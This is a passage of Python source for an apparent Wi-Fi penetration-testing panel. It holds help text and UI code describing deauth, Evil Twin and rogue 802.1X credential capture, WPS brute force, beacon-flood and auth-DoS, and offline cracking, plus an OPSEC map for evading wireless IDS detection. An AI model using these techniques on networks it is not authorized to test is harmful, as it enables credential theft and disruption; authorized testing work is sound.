          "the passive-handshake fallback and all cracking are silent."),
    "h": ("Probe harvest",
          "Lists the SSIDs the devices around you are actively searching for — "
          "the network names saved on their phones/laptops — plus which device "
          "is asking for each.",
          "airodump-ng listens (receive-only) and logs probe-request frames; the "
          "panel tallies the unique SSIDs and the MACs probing for them. Those "
          "names are ready-made lures to clone for a known-beacon or Evil-Twin "
          "attack, and map who is physically present.",
          "A monitor-mode radio. Works on any card (listen-only).",
          "Passive — receive only, transmits nothing. The devices never see you."),
    "d": ("Crack lab",
          "The advanced offline cracking workbench — everything beyond the "
          "one-button Smart crack, for when you want to drive the attack by hand.",
          "Menu of real hashcat/John tools: speed benchmark (-m 22000), custom "
          "mask (-a 3), combinator of two lists (-a 1), John-rule mutation, "
          "ISP/vendor weak-PSK generation (hcxpsktool), bulk-convert every "
          "capture to .hc22000, export recovered keys (CSV+JSON), import/merge an "
          "external potfile, filter a harvest down to one ESSID (hcxhashtool), an "
          "auto-crack watcher for new captures, resume an interrupted session "
          "(--restore), and prune captures with no handshake/PMKID.",
          "hashcat (ideally a GPU) and/or aircrack-ng; hcxtools for some tools.",
          "Offline — reads captures, transmits nothing."),
    "7": ("mdk4 toolkit",
          "A second, stronger active TX engine for jobs aireplay can't push hard "
          "enough — a hard deauth, a beacon flood test, and an auth DoS stress "
          "test for your OWN AP.",
          "Mode d sends a heavier deauth that often drops clients a standard "
          "aireplay deauth can't; mode b floods beacons with SSID names you "
          "supply (test only); mode a hammers an AP with auth frames to stress it. "
          "Pins the target channel and warns on PMF first. Hard capability gate — "
          "nothing runs without a real injecting radio and mdk4 installed.",
          "Injection + an AP in range, mdk4 installed. Authorized use only.",
          "LOUD — sustained transmission, very visible to the AP and any WIDS. "
          "The beacon/auth-DoS modes are for your own equipment only."),
    "0": ("Enterprise EAP",
          "The only password path for WPA-Enterprise (802.1X) networks, which "
          "have NO pre-shared key: stand up a rogue AP and capture the login "
          "credential a client leaks when it tries to authenticate.",
          "hostapd-wpe hosts a rogue RADIUS/AP impersonating the target; a client "
          "that attempts EAP auth leaks its username and the MSCHAPv2 "
          "challenge/response, which the panel logs. That hash cracks offline "
          "(asleap or hashcat -m 5500). If the Arch package shipped no TLS "
          "certs/eap_user, it offers to generate them locally with openssl "
          "(one-time, no network). Hard-gated; nothing is faked.",
          "AP-mode + injection card, hostapd-wpe, and a WPA-Enterprise target.",
          "LOUD — a rogue 802.1X AP broadcasting on air; fully visible and the "
          "credentials only arrive if a real client tries to associate."),
    "9": ("History",
          "A timestamped log of every attack this panel actually ran, and how it "
          "turned out — your audit trail for an engagement.",
          "Appends one honest line per action (only what really happened) to "
          "lancut_history.log in the working directory. This view shows the last "
          "40 entries and the total, and can clear the log.",
          "Nothing — works offline.",
          "Local only — reads/writes a file, transmits nothing."),
    "?": ("Help",
          "This screen — a plain-language explanation of exactly what every "
          "panel function does, what it needs, and how loud it is on air.",
          "Pick any function key for its full detail (what it does, how it works, "
          "what it needs, OPSEC). The M key opens the Methodology — the "
          "professional kill-chain mapped onto these menu actions.",
          "Nothing.",
          "Informational only — transmits nothing."),
    "q": ("Quit",
          "Exit the panel cleanly and put your wireless card back the way it was.",
          "Tears down monitor mode and restores the adapter to managed mode with "
          "its real MAC before exiting — the same restore runs on every exit path, "
          "so the card is never left spoofed or in monitor mode.",
          "Nothing.",
          "The interface restore is the only on-air effect, and it is the normal "
          "managed-mode return — no attack traffic."),
}

# Help-index order: matches the panel's own RECON → ATTACK → CRACK → ENGAGE →
# SYSTEM grouping so the Help list reads top-to-bottom like the menu, not in
# dict-insertion order.
FUNC_HELP_ORDER = [
    "1", "4", "i", "f", "u", "m", "h",                    # RECON
    "y", "z", "a", "2", "3", "5", "p", "e", "0", "7",     # ATTACK
    "d", "x", "b", "v", "6", "g", "w", "r", "8",          # CRACK
    "c", "o",                                              # ENGAGE
    "n", "9", "j", "k", "?", "s", "q",                    # SYSTEM
]


def _wrap(text, width):
    """Word-wrap plain text to `width` columns → list of lines."""
    out, line = [], ""
    for word in text.split():
        if line and len(line) + 1 + len(word) > width:
            out.append(line)
            line = word
        else:
            line = f"{line} {word}" if line else word
    if line:
        out.append(line)
    return out


def do_help(state):
    """Detailed explanation of what each panel function actually does."""
    while True:
        _clear_screen()
        _top("// HELP", f"{GHOST}what each function does{RESET}")
        _row(f"{GHOST}pick a function key for the full detail, or b to go "
             f"back{RESET}")
        _sep()
        # Listed in the panel's own menu order, then any key not in that list.
        _ordered = ([k for k in FUNC_HELP_ORDER if k in FUNC_HELP]
                    + [k for k in FUNC_HELP if k not in FUNC_HELP_ORDER])
        for key in _ordered:
            h = FUNC_HELP[key]
            _row(f" {_FRAME}[{NEON_CYAN}{BOLD}{key}{RESET}{_FRAME}]{RESET} "
                 f"{h[0]}", f"{GHOST}{h[1][:34]}{RESET}")
        _sep()
        _row(f" {_FRAME}[{NEON_CYAN}M{RESET}{_FRAME}]{RESET} Methodology "
             f"{GHOST}— the pro kill-chain, mapped to the panel{RESET}")
        _row(f" {_FRAME}[{NEON_CYAN}b{RESET}{_FRAME}]{RESET} Back to panel")
        _bot()
        pick = ask("help", default="b").strip().lower()
        if pick in ("b", ""):
            return
        if pick == "m":
            do_method(state)          # the methodology reference lives here now
            continue
        h = FUNC_HELP.get(pick)
        if not h:
            continue
        title, does, how, needs, opsec = h
        _clear_screen()
        _top(f"// {title}", f"{GHOST}[ {pick} ]{RESET}")
        _row("")
        nlvl = _noise_level(pick, state.get("injection"),
                            bool(state.get("active")))
        glyph, word, ncol = _noise_badge(nlvl)
        _row(f" {ncol}{BOLD}▸ ON-AIR: {glyph} {word.upper()}{RESET}")
        for ln in _wrap(NOISE_WHY.get(pick, ""), PANEL_W - 6):
            _row(f"   {GHOST}{ln}{RESET}")
        _row("")
        for label, body, col in (("WHAT IT DOES", does, NEON_GREEN),
                                 ("HOW IT WORKS", how, NEON_CYAN),
                                 ("NEEDS", needs, NEON_YELLOW),
                                 ("OPSEC", opsec, NEON_PINK)):
            _row(f" {col}{BOLD}▸ {label}{RESET}")
            for ln in _wrap(body, PANEL_W - 6):
                _row(f"   {ln}")
            _row("")
        _bot()
        ask("press Enter", default="")


def do_noise(state):
    """OPSEC noise map: every function grouped by how loud it is on air —
    live-aware (card injection + active-probe) — with the honest reason for each.
    Nothing here is cosmetic; 'silent' means it truly transmits nothing."""
    while True:
        m = _panel_model(state)
        inj = state.get("injection")
        _clear_screen()
        _top("// NOISE MAP", f"{GHOST}how loud is each action?{RESET}")
        _row(f" {_noise_legend()}")
        _sep()
        if state.get("offline"):
            ctx = "OFFLINE — the radio is off; nothing here can transmit."
        elif inj is False:
            ctx = ("your card is RX-only (can't inject) — every loud/noisy active "
                   "attack is BLOCKED, so in practice you are silent-only now.")
        elif inj is True:
            ctx = ("your card CAN inject — the active attacks below really do "
                   "transmit and are visible on air.")
        else:
            ctx = "injection untested — run Card check (4) to confirm."
        for ln in _wrap(ctx, PANEL_W - 4):
            _row(f" {GHOST}{ln}{RESET}")
        if state.get("active"):
            _row(f" {NEON_YELLOW}Active discovery is ON — Scan also sends probe "
                 f"requests (noisy).{RESET}")
        _sep()
        items = [x for _t, _h, g in m["menu"] for x in g]
        buckets = {0: [], 1: [], 2: [], 3: []}
        for x in items:
            buckets[x["noise"]].append(x)
        for lvl in (3, 2, 1, 0):
            group = buckets[lvl]
            if not group:
                continue
            glyph, word, col = _noise_badge(lvl)
            _row(f" {col}{BOLD}{glyph} {word.upper()}{RESET} "
                 f"{GHOST}— {len(group)} action(s){RESET}")
            for x in group:
                tag = f"{_FRAME}[{NEON_CYAN}{BOLD}{x['key']}{RESET}{_FRAME}]{RESET}"
                blocked = (x["noise"] >= 2 and not x["lit"])
                right = (f"{RED}blocked{RESET} {_noise_meter(x['noise'])}" if blocked
                         else _noise_meter(x["noise"]))
                _row(f"   {tag} {x['label']}", right)
            _row("")
        _sep()
        _row(f" {NEON_PINK}{BOLD}▸ DETECTABILITY (WIDS){RESET}")
        for ln in _wrap(
                "A wireless IDS flags loud over quiet: broadcast deauth (3) is "
                "the #1 trigger — anomalous deauth floods are exactly what a WIDS "
                "watches for. Prefer PMKID / silent capture (no deauth). Active "
                "probes and a boosted TX widen your signature.", PANEL_W - 6):
            _row(f"   {GHOST}{ln}{RESET}")
        _row(f"   {GHOST}reduce it: {RESET}"
             f"{NEON_GREEN if state.get('jitter', True) else GHOST}jitter "
             f"{'on' if state.get('jitter', True) else 'off'}{RESET}{GHOST} · {RESET}"
             f"{NEON_GREEN if state.get('tx_stealth') else GHOST}TX-stealth "
             f"{'on' if state.get('tx_stealth') else 'off'}{RESET}{GHOST} · "
             f"vendor-OUI MAC {'on' if state.get('mac_vendor', True) else 'off'}"
             f" (Settings s){RESET}")
        _row("")
        _row(f" {GHOST}enter a function key for the full reason, or b to go "
             f"back{RESET}")
        _bot()
        pick = ask("noise", default="b").strip().lower()
        if pick in ("b", ""):
            return
        if pick in NOISE_WHY:
            lvl = _noise_level(pick, inj, bool(state.get("active")))
            glyph, word, col = _noise_badge(lvl)
            h = FUNC_HELP.get(pick)
            title = h[0] if h else pick
            _clear_screen()
            _top(f"// {title}", f"{col}{glyph} {word.upper()}{RESET}")
            _row("")
            _row(f" {col}{BOLD}▸ ON-AIR: {glyph} {word.upper()}{RESET}  "
                 f"{_noise_meter(lvl)}")
            _row(f"   {GHOST}footprint {NOISE_PCT[lvl][1]} — "
                 f"{NOISE_PCT[lvl][2]}{RESET}")
            _row("")
            for ln in _wrap(NOISE_WHY[pick], PANEL_W - 6):
                _row(f"   {GHOST}{ln}{RESET}")
            _row("")
            _bot()
            ask("press Enter", default="")


# ─── panel layouts ───────────────────────────────────────────────────────────
# Two independent axes: COLOR theme (THEMES) and PANEL layout (LAYOUTS). A layout
# only changes the structure/shape of the screen; it reads the SAME data model
# (_panel_model) as every other layout, so nothing a layout shows can drift from
# real state — the honesty rule holds across all of them. Color themes are
# untouched: every layout renders through the active palette globals.
LAY_W = 62   # default content width for the frameless layouts (classic keeps
             # PANEL_W). The live width is a settings knob: panel() pushes
             # state["layout_width"] into _LAY_W, and every frameless renderer +
             # _hair/_rule read it via _layw() so one layout can't drift wider.
_LAY_W = LAY_W


def _layw():
    """Current frameless content width (settings-driven, clamped sane)."""
    return max(40, min(100, _LAY_W))


def _lpad(s, w):
    """Pad a (possibly colored) string to visible width w."""
    return s + " " * max(0, w - _vlen(s))


def _two(left, right, lw):
    """Print a two-column frameless row: left padded to lw, then right."""
    print("  " + _lpad(left, lw) + "  " + right)


def _hair(w=None):
    """A thin full-width gradient underscore — the frameless layouts' chrome."""
    w = w or _layw()
    t = THEMES[CURRENT_THEME]
    print("  " + _gradient_line("▁" * w, t[6], t[1]))


def _rule(w=None):
    w = w or _layw()
    print(f"  {GRID}╶{'─' * (w - 2)}╴{RESET}")


def _wordmark():
    """Sleek letter-spaced gradient LANCUT wordmark (glitches on mrrobot)."""
    t = THEMES[CURRENT_THEME]
    base = _glitch("LANCUT", 0.05) if is_mrrobot() else "LANCUT"
    return _gradient_line("  ".join(base), t[0], t[1])


def _sect(label, w):
    """A frameless section header: ── LABEL ──────."""
    rule = "─" * max(0, w - len(label) - 4)
    return f"{GHOST}── {RESET}{NEON_CYAN}{BOLD}{label}{RESET} {GRID}{rule}{RESET}"


def _hdr_rows(m, w):
    """Shared, right-justified status rows for the detailed frameless layouts —
    one consistent header so every layout reports the same real fields the same
    way (radio · haul · opsec · scope). Returns ready strings (content only)."""
    rows = []

    def pair(label, val, right=""):
        s = f"{GHOST}{label:<7}{RESET}{val}"
        rows.append(_lpad(s, w - _vlen(right)) + right)
    pair("radio",
         f"{NEON_CYAN}{BOLD}{m['iface']}{RESET} {GHOST}· {m['band']}{RESET}",
         f"{GHOST}injection {RESET}{m['inj_badge']}")
    pair("haul",
         f"{NEON_GREEN}{m['naps']}{RESET} AP {GHOST}·{RESET} "
         f"{NEON_GREEN}{m['ncli']}{RESET} cli {GHOST}·{RESET} "
         f"{NEON_YELLOW}{m['ncap']}{RESET} cap", m["engine"])
    if m["opsec"]:
        pair("opsec", f"{GHOST}{m['mac']}{RESET}", m["opsec"])
    if m["nscope"]:
        pair("scope", f"{NEON_YELLOW}{m['nscope']} in scope{RESET}",
             f"{GHOST}out-of-scope blocked{RESET}")
    return rows


def _hdr_compact(m):
    """Shared dense status lines for the chip-style layouts (blade/prompt/
    corners). Same real fields, just not right-justified."""
    lines = [
        f"{NEON_CYAN}{BOLD}{m['iface']}{RESET} {GHOST}· {m['band']} ·{RESET} "
        f"injection {m['inj_badge']}",
        f"{NEON_GREEN}{m['naps']}{RESET} AP {GHOST}·{RESET} "
        f"{NEON_GREEN}{m['ncli']}{RESET} cli {GHOST}·{RESET} "
        f"{NEON_YELLOW}{m['ncap']}{RESET} cap {GHOST}·{RESET} {m['engine']}",
    ]
    if m["opsec"]:
        lines.append(f"{m['opsec']} {GHOST}{m['mac']}{RESET}")
    if m["nscope"]:
        lines.append(f"{NEON_YELLOW}scope {m['nscope']}{RESET} "
                     f"{GHOST}in scope · out-of-scope blocked{RESET}")
    return lines


def _menu_detail_rows(m, w, indent="   "):
    """Shared detailed menu renderer (key + label + right-aligned note, note
    truncated to width). Used by hairline/powerline so they stay identical."""
    out = []
    for title, hint, items in m["menu"]:
        out.append(f"{NEON_CYAN}◂ {BOLD}{title}{RESET}  {GHOST}{hint}{RESET}")
        for x in items:
            key = (f"{NEON_CYAN}{BOLD}{x['key']}{RESET}" if x["lit"]
                   else f"{GHOST}{x['key']}{RESET}")
            lbl = x["label"] if x["lit"] else f"{GHOST}{x['label']}{RESET}"
            star = (f" {NEON_YELLOW}★{RESET}" if x.get("star") and x["lit"]
                    else "")
            left = f"{indent}{key}  {lbl}{star}"
            avail = w - _vlen(left) - 1
            raw = x["note"]
            if len(raw) > avail:
                raw = raw[:max(1, avail - 1)] + "…"
            col = GHOST if x["lit"] else RED
            out.append(_lpad(left, w - len(raw)) + f"{col}{raw}{RESET}")
        out.append("")
    return out


def _chip(it):
    """A compact 'key word' action chip, greyed when the action isn't usable."""
    if it["lit"]:
        k = f"{NEON_CYAN}{BOLD}{it['key']}{RESET}"
        w = it["short"]
    else:
        k = f"{GHOST}{it['key']}{RESET}"
        w = f"{GHOST}{it['short']}{RESET}"
    star = f"{NEON_YELLOW}★{RESET}" if it.get("star") and it["lit"] else ""
    return f"{k} {w}{star}"


def _wrap_chips(chips, width):
    """Lay chips into rows no wider than `width` visible cells."""
    rows, cur, curw = [], "", 0
    for c in chips:
        add = (2 if cur else 0) + _vlen(c)
        if cur and curw + add > width:
            rows.append(cur)
            cur, curw = c, _vlen(c)
        else:
            cur = (cur + "  " + c) if cur else c
            curw += add
    if cur:
        rows.append(cur)
    return rows


def band_of(ap):
    """The REAL band of an AP: '2.4', '5', '6', or '?' when genuinely unknown.
    Truth sources, in order: (1) the scan's verified 6 GHz tag — set ONLY when the
    scan actually ran on 6 GHz (_tag_band), never from a bare number; (2) the real
    channel number for 2.4 vs 5 GHz. It never guesses 6 GHz from a channel number,
    because 6 GHz channels (1-233) overlap both 2.4 and 5 GHz numbering — guessing
    is exactly how a band gets mislabelled. Accepts an AP dict or a bare channel."""
    ch = ap.get("channel") if isinstance(ap, dict) else ap
    if isinstance(ap, dict) and ap.get("band") == "6ghz":
        return "6"
    try:
        n = int(str(ch).strip())
    except (ValueError, TypeError):
        return "?"
    if n <= 0:
        return "?"          # airodump writes -1/0 before it has locked the channel
    if n <= 14:
        return "2.4"
    if n <= 177:
        return "5"
    return "?"              # out of the 2.4/5 GHz plan and not a verified 6 GHz tag


def channel_freq(ap):
    """Exact centre frequency in MHz for an AP's channel, computed from the 802.11
    channel plan (not guessed), or None when the channel/band is unknown."""
    band = band_of(ap)
    ch = ap.get("channel") if isinstance(ap, dict) else ap
    try:
        n = int(str(ch).strip())
    except (ValueError, TypeError):
        return None
    if band == "2.4":
        return 2484 if n == 14 else 2412 + (n - 1) * 5
    if band == "5":
        return 5000 + n * 5
    if band == "6":
        return 5950 + n * 5          # 6 GHz: ch 1 = 5955 MHz
    return None


def card_can_6ghz(iface):
    """True if THIS card's radio actually exposes 6 GHz — the real gate for any
    6 GHz attack (never assumed from the target, only from the adapter)."""
    return phy_has_6ghz(iface_phy(iface))


def _airodump_lock_args(ap):
    """airodump-ng args that LOCK capture to one AP's channel. 2.4/5 GHz use the
    proven `-c <channel>`; 6 GHz uses `-C <MHz>` (airodump-ng 1.7 has no 6 GHz
    channel letter, so it's pinned by frequency). Falls back to `-c <channel>`
    if the 6 GHz frequency can't be resolved."""
    ch = ap.get("channel") if isinstance(ap, dict) else ap
    if band_of(ap) == "6":
        f = channel_freq(ap)
        if f:
            return ["-C", str(f)]
    return ["-c", str(ch)]


def _tune_iface(iface, ap):
    """Put the card on an AP's channel. 2.4/5 GHz use the proven `iw set channel`;
    6 GHz needs REAL frequency tuning (`iw set freq <MHz>`) because the bare
    channel number is ambiguous across bands — `set channel <N>` would land the
    radio on the wrong band. Returns True if a tune command was issued."""
    ch = ap.get("channel") if isinstance(ap, dict) else ap
    _mark_rf_touched()
    if band_of(ap) == "6":
        f = channel_freq(ap)
        if not f:
            return False
        run(["iw", "dev", iface, "set", "freq", str(f)])
        return True
    run(["iw", "dev", iface, "set", "channel", str(ch)])
    return True


def _band_tag(band):
    """Short on-screen band tag for a band string from band_of()."""
    return {"2.4": "2G", "5": "5G", "6": "6G"}.get(band, "")


def _band_cell(ap, width=4):
    """Fixed-width, COLOUR-CODED band label for scan tables: 2.4G (green) / 5G
    (cyan) / 6G (yellow) / ? — so the GHz of every network reads at a glance."""
    b = band_of(ap)
    col = {"2.4": NEON_GREEN, "5": NEON_CYAN, "6": NEON_YELLOW}.get(b, GHOST)
    lbl = {"2.4": "2.4G", "5": "5G", "6": "6G"}.get(b, "?")
    return f"{col}{lbl:<{width}}{RESET}"


def _chan_num(ap):
    """Plain channel number for the CH column ('?' until airodump resolves it)."""
    ch = ap.get("channel") if isinstance(ap, dict) else ap
    try:
        n = int(str(ch).strip())
        return str(n) if n > 0 else "?"
    except (ValueError, TypeError):
        return "?"


def fmt_channel(ap):
    """Compact, TRUTHFUL channel label for tables: '36·5G', '6·2G', '37·6G', or a
    plain '?' when the real channel isn't known yet (airodump reports -1 until it
    locks on). Never prints a channel the data doesn't actually support."""
    ch = (ap.get("channel") if isinstance(ap, dict) else ap)
    try:
        n = int(str(ch).strip())
        if n <= 0:
            return "?"
    except (ValueError, TypeError):
        return "?"
    tag = _band_tag(band_of(ap))
    return f"{n}·{tag}" if tag else str(n)


def channel_detail(ap):
    """Full, exact channel readout for detail views: 'ch 36 · 5 GHz · 5180 MHz',
    or an honest 'ch unknown' when airodump hasn't resolved it. Everything shown
    is real: the channel is airodump's, the band is verified, the frequency is
    computed from the channel plan."""
    ch = (ap.get("channel") if isinstance(ap, dict) else ap)
    try:
        n = int(str(ch).strip())
        if n <= 0:
            return "ch unknown (not yet resolved)"
    except (ValueError, TypeError):
        return "ch unknown (not yet resolved)"
    band = band_of(ap)
    bl = {"2.4": "2.4 GHz", "5": "5 GHz", "6": "6 GHz"}.get(band, "band ?")
    freq = channel_freq(ap)
    return f"ch {n} · {bl}" + (f" · {freq} MHz" if freq else "")


def _chan_band(ch):
    """Back-compat shim: short 2G/5G/6G tag. Delegates to band_of (honest about
    6 GHz — a bare number can't prove 6 GHz, so it won't claim it)."""
    return _band_tag(band_of(ch)) or "  "


def _cli_tag(n):
    """Client-count chip: green when a client is present (faster capture)."""
    return f"{NEON_GREEN}{n}c{RESET}" if n else f"{GHOST}0c{RESET}"


def _target_full(a, ess=18):
    """A rich, consistent one-line target readout used by every targets view:
    bars · coloured dBm · clients · ch+band · SECURITY · ESSID. Real scan data."""
    # Prefer the real band tag (from a 6 GHz survey) over the ambiguous
    # channel-number heuristic; flag 6E so it's clear why it's recon-only.
    if a.get("band") == "6ghz":
        band = f"{NEON_YELLOW}6E{RESET}"
    else:
        band = f"{_chan_band(a['channel'])}{RESET}"
    return (f"{_signal_bars(a['power'])} {_dbm(a['power'])}{GHOST}dBm{RESET} "
            f"{_cli_tag(a['clients']):>3} {GHOST}ch{str(a['channel']):>3} "
            f"{band} {_sec_tag(a, pad=4)} "
            f"{NEON_PINK}{str(a['essid'])[:ess]}{RESET}")


def _target_rows(m, n=7):
    """Compact left-column target rows (fit the split layout's 32-col column)."""
    rows = []
    for a in m["top"][:n]:
        ess = _lpad(str(a["essid"])[:11], 11)
        rows.append(f"{NEON_PURPLE}▎{RESET}{NEON_PINK}{ess}{RESET} "
                    f"{_dbm(a['power'])} {_signal_bars(a['power'])} "
                    f"{_cli_tag(a['clients'])} {GHOST}{fmt_channel(a)}{RESET}")
    return rows


def _chip_column(m, width):
    """Right-column action chips grouped by section, wrapped to `width`."""
    out, body = [], width - 8
    for title, hint, items in m["menu"]:
        rows = _wrap_chips([_chip(it) for it in items], body)
        for i, r in enumerate(rows):
            head = (f"{NEON_PURPLE}{BOLD}{title[:6]:<7}{RESET}" if i == 0
                    else " " * 7)
            out.append(f"{head} {r}")
    return out


def _draw_top_targets_block(m):
    """The classic 'TOP TARGETS' preview (used by layouts that don't inline
    targets). Real data only."""
    if not m["top"] or not m.get("show_targets", True):
        return
    n = len(m["top"])
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}TOP TARGETS{RESET} "
          f"{GHOST}· strongest first · {n} seen{RESET}")
    for a in m["top"][:3]:
        print(f"    {_target_full(a)}")


def _item_row(it):
    """One framed menu row for the classic layout. The note is truncated to the
    space left after the key/label so a long note can never break the frame."""
    if it["lit"]:
        tag = f"{_FRAME}[{NEON_CYAN}{BOLD}{it['key']}{RESET}{_FRAME}]{RESET}"
        lbl = it["label"]
        ncol = GHOST
    else:
        tag = f"{GHOST}[{it['key']}]{RESET}"
        lbl = f"{GHOST}{it['label']}{RESET}"
        ncol = RED
    star = f" {NEON_YELLOW}★{RESET}" if it.get("star") and it["lit"] else ""
    left = f" {tag} {lbl}{star}"
    avail = PANEL_W - 2 - _vlen(left) - 2      # keep ≥2-space gap to the border
    raw = it["note"]
    if len(raw) > avail:
        raw = raw[:max(1, avail - 1)] + "…"
    _row(left, f"{ncol}{raw}{RESET}")


def _space(m):
    """A blank spacer line — suppressed in compact density (honest: removes only
    whitespace, never data)."""
    if m.get("density") != "compact":
        print()


def _card(title, lines, w):
    """A rounded box tile: titled top border, colored content lines padded to the
    inner width, bottom border. Returns a list of strings (no leading indent) so a
    caller can stack them or place two side by side via _two()."""
    bar = "─" * max(0, w - len(title) - 4)
    out = [f"{GRID}╭{RESET} {NEON_CYAN}{BOLD}{title}{RESET} {GRID}{bar}╮{RESET}"]
    for ln in lines:
        out.append(f"{GRID}│{RESET} " + _lpad(ln, w - 4) + f" {GRID}│{RESET}")
    out.append(f"{GRID}╰{'─' * (w - 2)}╯{RESET}")
    return out


# ─── on-air loudness (OPSEC): how detectable each action is ───────────────────
# An HONEST RF-noise rating for every function. It is LIVE: the level changes
# with the card's injection ability and the Active-discovery setting, because
# that's what actually changes what goes on air. Nothing here is cosmetic — each
# level reflects frames the tool really transmits (or doesn't). No-fake rule:
# a "silent" action must truly transmit nothing.
NOISE_SCALE = [
    ("silent", "○"),   # 0 receive-only / offline — transmits NOTHING
    ("quiet",  "◔"),   # 1 one brief, tiny transmission (a test / a single exchange)
    ("noisy",  "◑"),   # 2 active, directed frames to a target
    ("loud",   "●"),   # 3 sustained / broadcast TX — very visible, lockout risk
]


def _noise_level(key, inj, active):
    """Live loudness LEVEL (0..3) for a menu key, given the card's injection
    state and whether Active discovery is on."""
    if key == "1":
        return 2 if active else 0        # passive listen; probe requests if active
    if key in ("4", "f"):
        return 1                         # injection test sends a few frames
    if key == "a":
        return 3 if inj else 0           # active deauth/PMKID path vs passive
    if key == "2":
        return 2 if inj else 0           # targeted deauth vs passive wait
    if key == "3":
        return 3                         # deauth frames (burst → area broadcast)
    if key == "5":
        return 2                         # association frames to one AP
    if key == "p":
        return 3                         # online PIN brute (offline Pixie = 1 exchange)
    if key == "e":
        return 3                         # rogue AP + continuous deauth — loudest
    if key == "0":
        return 3                         # Enterprise EAP — rogue 802.1X AP broadcasting
    if key == "7":
        return 3                         # mdk4 — strong active TX (deauth/flood/DoS)
    if key == "y":
        return 3 if inj else 0           # auto-pwn: WPS/deauth/PMKID vs passive
    if key == "d":
        return 0                         # Crack Lab — offline only
    return 0                             # everything else: offline / receive-only


def _noise_badge(level):
    """Coloured (glyph, word, color) for a loudness level, from the live palette."""
    cols = [NEON_GREEN, NEON_CYAN, NEON_YELLOW, RED]
    word, glyph = NOISE_SCALE[level]
    return glyph, word, cols[level]


def _noise_legend():
    """One-line legend of the loudness scale in the live palette."""
    cols = [NEON_GREEN, NEON_CYAN, NEON_YELLOW, RED]
    parts = []
    for i, (word, glyph) in enumerate(NOISE_SCALE):
        parts.append(f"{cols[i]}{glyph} {word} {NOISE_PCT[i][1]}{RESET}")
    return f"{GHOST}on-air: {RESET}" + f"{GHOST} · {RESET}".join(parts)


# Quantified loudness per level — a representative % and an honest RANGE — so every
# action shows EXACTLY how loud/silent it is, not just a word. This maps on-air
# transmission footprint (0 = zero TX, receive-only) onto a 0–100% meter.
NOISE_PCT = [
    (0,   "0%",      "zero TX — receive-only, transmits nothing"),
    (15,  "5–20%",   "one brief, tiny transmission"),
    (55,  "40–70%",  "active, directed frames to a target"),
    (95,  "85–100%", "sustained / broadcast TX — maximum footprint"),
]


def _noise_meter(level, width=12):
    """A coloured loud↔silent meter bar + % for a loudness level (live palette).
    Silent (0%) is an empty bar; loud (~95%) is nearly full and red."""
    level = max(0, min(3, int(level)))
    cols = [NEON_GREEN, NEON_CYAN, NEON_YELLOW, RED]
    pct, rng, _why = NOISE_PCT[level]
    filled = round(width * pct / 100)
    bar = f"{cols[level]}{'▰' * filled}{GRID}{'▱' * (width - filled)}{RESET}"
    return f"{bar} {cols[level]}{BOLD}{rng:>7}{RESET}"


def noise_line(key, state):
    """One honest loudness line for an action, live-aware (injection + active probe):
    meter + range + the one-word level + why. Any action can print this so the
    operator sees EXACTLY how loud it will be before running it."""
    lvl = _noise_level(key, state.get("injection"), bool(state.get("active")))
    _glyph, word, col = _noise_badge(lvl)
    return (f"  {GHOST}on-air:{RESET} {_noise_meter(lvl)}  {col}{BOLD}{word.upper()}"
            f"{RESET} {GHOST}— {NOISE_PCT[lvl][2]}{RESET}")


# Why each function has the loudness it does (honest; the chart adds live caveats).
NOISE_WHY = {
    "1": "airodump listens passively — transmits nothing. If Active discovery is "
         "ON it also sends probe requests (→ noisy).",
    "4": "runs a short injection test — transmits a few frames to measure whether "
         "the card can inject.",
    "f": "brings the new adapter up and runs a short injection test on it — a "
         "few frames, like Card Check. Switching itself is otherwise quiet.",
    "z": "waits for a device to reconnect on its own; zero transmission by design.",
    "a": "adaptive: an injecting card deauths + solicits PMKID (loud); a "
         "receive-only card falls back to passive capture (silent).",
    "2": "injecting card → deauths a client to force a quick reconnect (short "
         "targeted burst, noisy); receive-only card → waits passively (silent).",
    "3": "transmits 802.11 deauth frames — a single target is a burst, the area "
         "sweep broadcasts to every AP. The loudest, most visible action.",
    "5": "hcxdumptool associates with the AP to solicit the PMKID (RSN) hash — "
         "directed frames to one AP.",
    "p": "every PIN guess is transmitted to the router and logged by it; the "
         "online brute is sustained and risks a WPS lockout. Offline Pixie-Dust "
         "sends only ONE exchange (quiet), then cracks offline.",
    "e": "runs a full rogue access point (hostapd) broadcasting the target's "
         "ESSID plus a continuous deauth of the real AP — sustained, broadcast "
         "transmission and the single most visible thing you can do.",
    "u": "reads the last scan and classifies the target locally — no radio "
         "activity.",
    "i": "reads your card + installed tools locally — no radio activity.",
    "m": "reads the last scan and buckets APs by channel/band locally — no "
         "radio activity.",
    "b": "offline hashcat/aircrack against captures you already have — nothing "
         "on the radio.",
    "x": "offline hashcat/aircrack against a capture — nothing on the radio.",
    "v": "reads a capture file to check it — offline.",
    "6": "converts a capture to a hash file — offline.",
    "g": "builds a wordlist locally — offline.",
    "w": "lists wordlists on disk — offline.",
    "r": "reads cracked keys from the potfile — offline.",
    "8": "lists capture files on disk — offline.",
    "c": "edits the scope list locally — offline.",
    "o": "writes a report file — offline.",
    "?": "shows help text — offline.",
    "s": "edits settings locally — offline.",
    "n": "shows this chart — offline.",
    "7": "mdk4 strong active TX — hard deauth, beacon flood, or auth-DoS. Sustained "
         "broadcast/targeted frames; the loudest after Evil Twin.",
    "y": "auto-pwn runs the real active attacks per target (WPS/Pixie, PMKID, "
         "deauth) when the card can inject — loud; receive-only card → passive.",
    "0": "Enterprise EAP stands up a rogue hostapd-wpe 802.1X AP broadcasting the "
         "target's ESSID to make clients attempt auth — sustained broadcast TX, "
         "as loud and visible as Evil Twin.",
    "h": "probe harvest listens for the probe-request frames nearby devices emit "
         "on their own — receive-only, transmits nothing.",
    "9": "reads the local attack-history log file — offline, no radio activity.",
    "d": "Crack Lab — offline hashcat/aircrack only; nothing on the radio.",
    "j": "changes the card's MAC locally (down/up the interface) — no frames "
         "are transmitted.",
    "k": "kills running tools and restores the real MAC + managed mode — "
         "transmits nothing beyond the normal interface restore.",
    "q": "restores the card and exits — no transmission.",
}


def _panel_model(state):
    """Compute every display value + the menu spec ONCE, so all layouts render
    identical, real data. Returns a dict the layout functions draw from."""
    tools = state["tools"]
    offline = bool(state.get("offline"))
    inj = state["injection"]
    if inj is True:
        inj_badge = f"{GREEN}● working{RESET}"
    elif inj is False:
        inj_badge = f"{RED}● not working{RESET}"
    else:
        inj_badge = f"{DIM}● untested{RESET}"

    band_name = {"bg": "2.4GHz", "a": "5GHz", "abg": "2.4+5GHz", "6": "6GHz", "all": "2.4+5+6GHz"}.get(
